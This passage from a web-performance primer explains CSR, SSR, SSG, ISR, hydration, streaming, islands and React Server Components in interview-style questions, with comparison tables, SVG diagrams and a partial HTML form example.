- "One strategy for the whole app" — modern frameworks let you mix per route; that's the point.

**What follows from this topic**

This topic is where the whole primer's performance thread resolves into architecture. The tradeoffs are literally the **Core Web Vitals** from the Measurement topic: SSR/SSG optimize **LCP** and TTFB; hydration cost shows up as poor **INP** (Runtime topic — it's a long task on the main thread); reserving layout during streaming ties back to **CLS**. The hydration discussion connects to the **event loop** (hydration is main-thread work you must schedule/split) and to **data fetching** (server vs client state, request waterfalls). Once you can reason about *where* HTML is produced and *what it costs to make it interactive*, you can make the loading, runtime, and measurement topics add up to a coherent, per-page performance strategy rather than a pile of tips.

### Q1. Explain CSR vs SSR vs SSG vs ISR with a comparison table.

Four answers to "where and when is the HTML produced?":

- **CSR** — server sends an almost-empty HTML shell + a JS bundle; the browser fetches data and renders the DOM at runtime.
- **SSR** — the server renders full HTML **per request**, sends it, then the client hydrates it to interactive.
- **SSG** — the server renders HTML **once at build time**; static files served from a CDN.
- **ISR** — SSG that **re-generates** pages on a schedule (or on-demand) so static content stays fresh.

| | CSR | SSR | SSG | ISR |
|---|---|---|---|---|
| HTML produced | In browser, at runtime | On server, per request | At build time | At build, re-gen on schedule |
| TTFB | Fast (static shell) | Slower (render per req) | Fastest (CDN) | Fastest (CDN) |
| FCP / LCP | Slow (blank until JS) | Fast | Fastest | Fastest |
| Interactivity (INP) | After bundle runs | After hydration | After hydration | After hydration |
| SEO | Weakest (needs JS) | Strong | Strong | Strong |
| Data freshness | Real-time | Per request | Stale until rebuild | Periodically fresh |
| Server cost | Lowest | Highest (per-req compute) | Lowest | Low |
| Best for | Auth'd dashboards, apps | Personalized, dynamic pages | Blogs, docs, marketing | Catalogs, news, mostly-static |

No single winner — you pick per page (Q11). Note SSR and SSG/ISR both still hydrate on the client; the difference is *when the server did its render*.

### Q2. What is hydration and why is it expensive?

**Hydration** is the process where the client-side JS **re-runs the component tree over the already-rendered server HTML** to attach event listeners, wire up state, and make the static markup interactive. The server gave you a photograph of the UI; hydration brings it to life.

It's expensive because the browser has to:

1. **Download** the JS bundle (often as big as, or bigger than, the CSR bundle).
2. **Parse and execute** all that JS on the main thread.
3. **Re-build the component tree** and reconcile it against the existing DOM to attach handlers.

Critically, this is **main-thread work that happens right when the user sees the page and starts interacting** — so it directly hurts **INP**. A large app can spend hundreds of milliseconds hydrating, during which clicks and taps are dropped or queued (the uncanny valley, Q3). You paid to render on the server *and* you pay to hydrate on the client — sometimes more total work than CSR, but arranged so content appears sooner.

This cost is exactly what **partial hydration, islands, streaming, and RSC** (Q7, Q8, Q9) exist to reduce — by hydrating less, or nothing, of the page.

### Q3. What is the "uncanny valley" of hydration, and why is it a UX problem?

It's the window where the page **looks completely loaded but isn't interactive**. SSR delivered real HTML fast (great LCP), so the user sees a finished-looking page — buttons, inputs, menus — and naturally tries to use them. But hydration hasn't finished, so the event listeners aren't attached yet: clicks do nothing, or worse, they're *queued* and fire late in a confusing burst.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 212" role="img" aria-label="A timeline with a gap between the painted HTML and the end of hydration, in which taps do nothing" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">The uncanny valley of hydration</text>
  <rect x="14" y="40" width="96" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="62.0" y="64.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">HTML painted</text>
  <rect x="114" y="40" width="164" height="40" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="196.0" y="64.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">looks ready, is not</text>
  <rect x="282" y="40" width="104" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="334.0" y="64.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Interactive</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="14.0,100.0 379.0,100.0"/>
  <path d="M386.0,100.0L379.0,104.0L379.0,96.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="386" y="118" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">time</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="278.0,92.0 278.0,108.0"/>
  <text x="278" y="126" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">hydration done</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="160.0,140.0 160.0,109.0"/>
  <path d="M160.0,102.0L164.0,109.0L156.0,109.0Z" fill="var(--accent)"/>
  <text x="160" y="156" text-anchor="middle" font-size="11.5" fill="var(--accent)">user taps a button</text>
  <text x="160" y="172" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">no listener yet: dead or delayed click</text>
  <text x="200" y="202" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A spinner says wait. A painted button says click me.</text>
</svg>
```

```text
timeline:  [ HTML painted ]............[ hydration done ]
user sees:  looks ready! (taps button)    button finally works
result:     dead click / delayed action → feels broken
```

It's worse than a visible spinner because the page gives a **false affordance** — a spinner says "wait", a fully-rendered button says "click me" and then betrays that promise. This is precisely what **INP** captures: the interaction latency during the hydration gap. Mitigations: **stream and hydrate progressively** so interactive parts come alive sooner; use **islands/partial hydration** so critical controls hydrate first; keep bundles small; and defer non-critical hydration. Some frameworks also make server-rendered forms work *before* hydration (progressive enhancement) so the core action isn't dead during the gap.

### Q4. Walk through what the browser does for a CSR page load, step by step.

```text
1. GET /              → server returns a tiny HTML shell:
                         <div id="root"></div><script src="/app.js">
2. Browser parses HTML → sees the empty root, downloads app.js (large bundle)
3. Parse + execute JS  → framework boots on the main thread
4. App renders         → builds the DOM under #root (still no data)
5. Data fetch          → app calls /api/... (often only now, a waterfall)
6. Re-render with data → real content finally appears
7. Interactive         → listeners already attached during render
```

The consequences:

- **Slow FCP/LCP** — the screen is blank (or a skeleton) until steps 3-6 complete. Nothing meaningful paints until JS runs *and* data arrives.
- **Request waterfall risk** — HTML → JS → (parse) → data are often sequential, not parallel.
- **SEO/robustness cost** — with JS disabled or a weak crawler, there's no content.
- **Fast subsequent navigation** — once loaded, client-side routing swaps views without full page reloads, which is CSR's real strength.

CSR is great *after* the first load (SPA feel) but pays for it *at* the first load. That's the exact problem SSR/SSG solve by shipping real HTML in step 1.

### Q5. When is SSR the right choice, and what does it cost you?

**Choose SSR when the page is dynamic/personalized AND needs fast first paint or SEO** — content that changes per request or per user but must still render quickly and be indexable. Examples: a logged-in feed, a personalized product page, search results, anything where SSG can't pre-render because the content depends on the request (cookies, geo, query params, real-time data).

What SSR buys you:

- **Fast FCP/LCP** — real HTML arrives immediately, no blank screen.
- **Strong SEO** — crawlers get full content without executing JS.
- **Per-request freshness** — data is current at render time.

What it costs:

- **Higher TTFB** — the server does work per request (render + data fetch) before the first byte; a slow render or slow upstream data directly raises TTFB, the floor under LCP.
- **Server cost & complexity** — you run compute for every request; you need caching, and code must be **isomorphic** (run on server and client) with no browser-only assumptions (`window`) at module scope.
- **Hydration cost** — you still ship and run the JS to hydrate, so INP is still at risk (Q2).

The senior nuance: SSR improves loading metrics but doesn't fix interactivity — watch INP, and reach for streaming/islands if hydration is heavy.

### Q6. When would you use SSG or ISR instead of SSR?

Use **SSG** when the content is **the same for everyone and changes rarely** — marketing pages, blogs, docs, landing pages, changelogs. You render once at build and serve pure static files from a CDN, which gives you the **best possible TTFB/LCP, lowest cost, and maximum robustness** (no server compute per request, nothing to fall over under load). The tradeoff: content is **frozen until the next build**, and you can't show per-user data server-side (you'd fetch it client-side after load).

Use **ISR** when content is *mostly* static but you don't want a full rebuild every time it changes — a large product catalog, a news site, docs that update through the day. ISR serves the static page but **revalidates it on a schedule** (e.g. "regenerate at most every 60s") or **on-demand** (regenerate when the CMS publishes). You get SSG's speed and cost with bounded staleness.

```text
SSG:  build ──render──> static file ──serve forever (until next build)
ISR:  build ──render──> static file ──serve──> [stale after 60s]
                                      └─ next request triggers background re-render
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 254" role="img" aria-label="Three requests to an ISR page: cached, stale with a background render, then fresh" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">ISR: regenerate at most every 60s</text>
  <rect x="14" y="36" width="118" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="73.0" y="55.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Within 60s</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="132.0,51.0 183.0,51.0"/>
  <path d="M190.0,51.0L183.0,55.0L183.0,47.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="190" y="36" width="196" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="288.0" y="55.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">cached page</text>
  <rect x="14" y="92" width="118" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="73.0" y="111.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">After 60s</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="132.0,107.0 183.0,107.0"/>
  <path d="M190.0,107.0L183.0,111.0L183.0,103.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="190" y="92" width="196" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="288.0" y="111.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">stale page, at once</text>
  <rect x="14" y="198" width="118" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="73.0" y="217.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Next request</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="132.0,213.0 183.0,213.0"/>
  <path d="M190.0,213.0L183.0,217.0L183.0,209.0Z" fill="var(--accent)"/>
  <rect x="190" y="198" width="196" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="288.0" y="217.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">fresh page</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="73.0,122.0 73.0,159.0 183.0,159.0"/>
  <path d="M190.0,159.0L183.0,163.0L183.0,155.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="82" y="140" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">triggers</text>
  <rect x="190" y="144" width="196" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="288.0" y="163.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">re-render in background</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="288.0,174.0 288.0,191.0"/>
  <path d="M288.0,198.0L284.0,191.0L292.0,191.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="246" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">SSG stops at the first row: same file until the next build.</text>
</svg>
```

Decision rule: **content identical for all users? → SSG.** Same, but needs to refresh without a redeploy? → **ISR.** Differs per request/user? → **SSR** (Q5). Behind auth and highly interactive with no SEO need? → **CSR**.

### Q7. What is streaming SSR and what problem does it solve?

In classic SSR the server renders the **entire** page (including waiting on all data) before sending a single byte — so a slow database query for one section delays the *whole* page's TTFB. **Streaming SSR** flushes HTML to the browser **in chunks as each part becomes ready** (`Transfer-Encoding: chunked`), so the shell and fast content paint immediately while slow sections stream in behind them.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 236" role="img" aria-label="Classic SSR waits for all data before sending, streaming sends the shell first and the slow section later" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Classic SSR and streaming SSR</text>
  <text x="14" y="40" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Classic: nothing is sent until all data is in</text>
  <rect x="14" y="48" width="236" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="132.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">waiting for all data</text>
  <rect x="254" y="48" width="132" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="320.0" y="67.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">whole page</text>
  <text x="254" y="94" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">first byte</text>
  <text x="14" y="124" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Streaming: each part goes when it is ready</text>
  <rect x="14" y="132" width="62" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="45.0" y="151.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">shell</text>
  <rect x="80" y="132" width="70" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="115.0" y="151.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">header</text>
  <rect x="154" y="132" width="96" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="202.0" y="151.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">fallback</text>
  <rect x="254" y="132" width="132" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="320.0" y="151.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">slow section</text>
  <text x="14" y="178" text-anchor="start" font-size="11.5" fill="var(--accent)">first byte</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="14.0,194.0 379.0,194.0"/>
  <path d="M386.0,194.0L379.0,198.0L379.0,190.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="386" y="210" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">time</text>
  <text x="180" y="226" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The slow query delays its own section, not the page.</text>
</svg>
```

```text
Non-streaming:  [ wait for ALL data ]────────> send whole page  (late TTFB)
Streaming:      send shell now → send header → [slow section streams in later]
                the browser paints progressively instead of waiting
```

It solves the **"one slow query blocks everything"** problem: the user sees meaningful content sooner (better FCP/LCP), and the browser's **preload scanner** can start fetching assets referenced in the early chunks. Frameworks expose this via boundaries (e.g. React `<Suspense>`) that let a slow subtree stream in with a fallback while the rest renders.

Important nuance: streaming improves **first paint**, not hydration cost by itself. Combined with **selective/progressive hydration**, streamed sections can also hydrate as they arrive rather than all at once — but the core win is getting pixels on screen earlier without waiting for the slowest data.

### Q8. What are islands / partial hydration and why do they exist?

The **islands architecture** treats the page as **mostly static HTML with small interactive "islands"** — a search box, a carousel, an add-to-cart button — and ships/hydrates JS **only for those islands**, leaving everything else as zero-JS static content. It exists to attack the biggest SSR weakness: **hydrating the entire page** when 90% of it (headers, article text, footers) is never interactive.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 250" role="img" aria-label="A page of static HTML with two interactive islands that ship and hydrate JavaScript" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Islands: JS only where it is needed</text>
  <rect x="14" y="32" width="220" height="184" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="24" y="42" width="96" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="72.0" y="60.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">header</text>
  <rect x="128" y="42" width="96" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="176.0" y="60.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">search</text>
  <rect x="24" y="78" width="200" height="56" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="124.0" y="110.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">article text</text>
  <rect x="24" y="142" width="96" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="72.0" y="160.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">text</text>
  <rect x="128" y="142" width="96" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="176.0" y="160.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">add to cart</text>
  <rect x="24" y="178" width="200" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="124.0" y="196.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">footer</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="286.0,56.0 231.0,56.0"/>
  <path d="M224.0,56.0L231.0,52.0L231.0,60.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="286.0,156.0 231.0,156.0"/>
  <path d="M224.0,156.0L231.0,152.0L231.0,160.0Z" fill="var(--accent)"/>
  <text x="292" y="53" text-anchor="start" font-size="12.5" font-weight="600" fill="var(--accent)">island</text>
  <text x="292" y="69" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">ships JS</text>
  <text x="292" y="153" text-anchor="start" font-size="12.5" font-weight="600" fill="var(--accent)">island</text>
  <text x="292" y="169" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">ships JS</text>
  <text x="246" y="100" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">static HTML:</text>
  <text x="246" y="116" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">zero JS</text>
  <text x="200" y="238" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Each island hydrates on its own; the rest never does.</text>
</svg>
```

```text
Traditional SSR:  hydrate the WHOLE tree ──> big bundle, big main-thread cost
Islands:          static HTML everywhere
                  └─[ search island ]  └─[ cart island ]   ← only these ship + hydrate JS
```

Benefits:

- **Far less JS** downloaded and executed → better INP, less main-thread blocking.
- Islands can **hydrate independently and lazily** — on idle, on visibility, or on interaction — so nothing off-screen costs anything up front.
- The static majority is robust and instantly "done" (it was never going to be interactive).

Astro popularized this; the same idea appears as "partial hydration" elsewhere. **React Server Components** (Q9) reach a similar goal differently — server components render to HTML and never ship their JS, while client components are the interactive islands. The unifying insight: **most of a page doesn't need JavaScript, so don't ship or hydrate it.**

### Q9. How do React Server Components change the hydration story?

**React Server Components (RSC)** render **on the server and never send their JavaScript to the client** — only their output (a serialized description that becomes HTML/DOM). They can fetch data directly (async, on the server, close to the database) with no client-side data-fetching round trip. The interactive parts you explicitly mark as **Client Components** (`'use client'`), and *those* are the only things that ship and hydrate JS.

The effect on hydration: instead of hydrating the whole tree (classic SSR), you hydrate **only the client-component islands**, so the JS bundle and main-thread hydration cost shrink to the genuinely-interactive surface.

```text
Server Component (default): runs on server, ships HTML only, 0 client JS
Client Component ('use client'): ships JS, hydrates → interactive
```

Compared to islands frameworks like Astro, RSC does this within a single React tree and adds **server-side data fetching colocated with components** and streaming integration. The tradeoffs: a more complex mental model (which code runs where, the server/client boundary, what's serializable), and you need infrastructure that runs the server render. But the payoff is the same theme as islands and streaming — **ship and hydrate less JS** to fix the INP/hydration tax while keeping SSR's LCP/SEO wins.

### Q10. How do rendering strategies map onto Core Web Vitals?

They're the same tradeoff curve, expressed in metrics from the Measurement topic:

| Strategy | LCP (loading) | INP (interactivity) | CLS | TTFB |
|---|---|---|---|---|
| **CSR** | Poor — blank until JS+data | OK once booted, but blocked during boot | Risk from client-injected content | Good (static shell) |
| **SSR** | Good — real HTML fast | **At risk** — hydration is a long task | Good if space reserved | Higher — per-request render |
| **SSG** | Best — CDN static | At risk during hydration (less JS usually) | Good | Best |
| **ISR** | Best — CDN static | Same as SSG | Good | Best |
| **Islands/RSC** | Good/Best | **Best** — minimal hydration | Good | Good |

The through-lines:

- **LCP** is helped by producing HTML earlier → SSG/ISR/SSR beat CSR.
- **INP** is hurt by hydration → CSR blocks during boot; SSR hydrates a big tree; islands/RSC ship less JS and win.
- **TTFB** favors static (SSG/ISR from CDN) and penalizes per-request SSR.
- **CLS** is orthogonal — mostly about reserving layout space regardless of strategy — but streaming needs care so late chunks don't shift content.

This is why "SSR is faster" is too crude: SSR helps LCP and *risks* INP. The right answer names the metric, which is the senior tell.

### Q11. How do you choose a rendering strategy per page in a real app?

You **don't pick one for the whole app** — modern frameworks let you choose per route, and different pages have different needs. Decide with two questions: **Does the content differ per user/request?** and **Does it need fast first paint / SEO?**

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 266" role="img" aria-label="A decision tree from two questions to SSG, CSR or SSR" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Picking a strategy for one page</text>
  <rect x="90" y="32" width="220" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200.0" y="51.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Differs per user or request?</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="145.0,62.0 145.0,80.0 100.0,80.0 100.0,91.0"/>
  <path d="M100.0,98.0L96.0,91.0L104.0,91.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="255.0,62.0 255.0,80.0 300.0,80.0 300.0,91.0"/>
  <path d="M300.0,98.0L296.0,91.0L304.0,91.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="92" y="84" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">no</text>
  <text x="308" y="84" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">yes</text>
  <rect x="14" y="98" width="172" height="44" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="100" y="116" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Needs SEO</text>
  <text x="100" y="132" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">or fast first paint?</text>
  <rect x="214" y="98" width="172" height="44" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="300" y="116" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Needs SEO</text>
  <text x="300" y="132" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">or fast first paint?</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="54.0,142.0 54.0,167.0"/>
  <path d="M54.0,174.0L50.0,167.0L58.0,167.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="61" y="162" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">yes</text>
  <rect x="14" y="174" width="80" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="54.0" y="192.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">SSG</text>
  <text x="54" y="218" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">ISR if it</text>
  <text x="54" y="233" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">changes</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="146.0,142.0 146.0,167.0"/>
  <path d="M146.0,174.0L142.0,167.0L150.0,167.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="153" y="162" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">no</text>
  <rect x="106" y="174" width="80" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="146.0" y="192.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">CSR</text>
  <text x="146" y="218" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">is fine</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="254.0,142.0 254.0,167.0"/>
  <path d="M254.0,174.0L250.0,167.0L258.0,167.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="261" y="162" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">yes</text>
  <rect x="214" y="174" width="80" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="254.0" y="192.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">SSR</text>
  <text x="254" y="218" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">with</text>
  <text x="254" y="233" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">streaming</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="346.0,142.0 346.0,167.0"/>
  <path d="M346.0,174.0L342.0,167.0L350.0,167.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="353" y="162" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">no</text>
  <rect x="306" y="174" width="80" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="346.0" y="192.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">CSR</text>
  <text x="346" y="218" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">dashboard,</text>
  <text x="346" y="233" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">app</text>
  <text x="200" y="256" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Ask it per route, not once for the whole app.</text>
</svg>
```

- **Marketing pages, blog, docs, landing** → **SSG** (same for everyone, needs SEO + speed, changes rarely). ISR if it updates without a redeploy.
- **Product/catalog pages** → **ISR or SSR** — need SEO and freshness; ISR if bounded staleness is fine, SSR if truly per-request (pricing, inventory).
- **Personalized but public-facing** (a logged-in home feed that still wants fast paint) → **SSR** with streaming.
- **Dashboards / admin / apps behind auth** → **CSR** — no SEO need, highly interactive, data is per-user and real-time; the SPA nav is the priority.
- **Highly interactive widgets on an otherwise static page** → **islands / partial hydration**.

```text
per-user data?  ─no─> needs SEO/fast paint? ─yes─> SSG (or ISR if it changes)
     │                                        └no─> CSR fine
     └yes─> needs SEO/fast paint? ─yes─> SSR (+ streaming)
                                   └no──> CSR (dashboard/app)
```

State it as a tradeoff tied to metrics ("this page is SSG for LCP + SEO; the checkout is SSR for per-request data; the account dashboard is CSR because it's behind auth and nav-heavy"). That per-page reasoning is exactly what interviewers want.

### Q12. Is CSR really bad for SEO? What are the nuances?

The old answer was "yes, crawlers don't run JS." The modern answer is **"it's riskier and slower, so avoid it for content that must be indexed."**

Nuances:

- **Googlebot does execute JavaScript** — it renders CSR pages in a headless Chromium. So CSR *can* be indexed. But it happens in a **second, deferred pass** (render queue), which can lag, and it consumes crawl budget.
- **Other crawlers and social/link previews** (many smaller search engines, some social scrapers for Open Graph tags) **don't reliably run JS** — so a CSR page can show a blank preview when shared.
- **Reliability & timing** — if your JS errors, is slow, or data fetch fails during the crawler's render, content may be missed. SSR/SSG guarantees the content is in the initial HTML.
- **Meta tags** (title, description, canonical, OG) set by JS may be missed or seen late; server-rendered meta is safe.

Practical stance: **content you depend on for SEO or link previews → SSR/SSG/ISR** so it's in the HTML response. **Content behind auth or that doesn't need indexing → CSR is fine.** A common hybrid is SSR/SSG the public marketing/content pages and CSR the app. Don't rely on crawler JS execution for revenue-critical indexing.

### Q13. What is progressive enhancement and how does it relate to rendering strategies?

**Progressive enhancement** is building so the **core experience works with plain HTML (and minimal/no JS)**, then *enhancing* with JavaScript for richer interactivity. A form submits via a normal HTML `<form action>` and works even before JS loads; once JS arrives, it upgrades to client-side validation and no-reload submission.

It relates directly to the hydration gap (Q3): if your server-rendered form works via native HTML *before* hydration, the "uncanny valley" isn't a broken experience — the button does something even during the dead window. This is the philosophy behind frameworks like Remix (and native form actions elsewhere): SSR the HTML, make it functional without JS, then hydrate to enhance.

```html
<!-- Works before JS (native POST), enhanced after hydration -->
<form method="post" action="/subscribe">
  <input name="email" type="email" required />
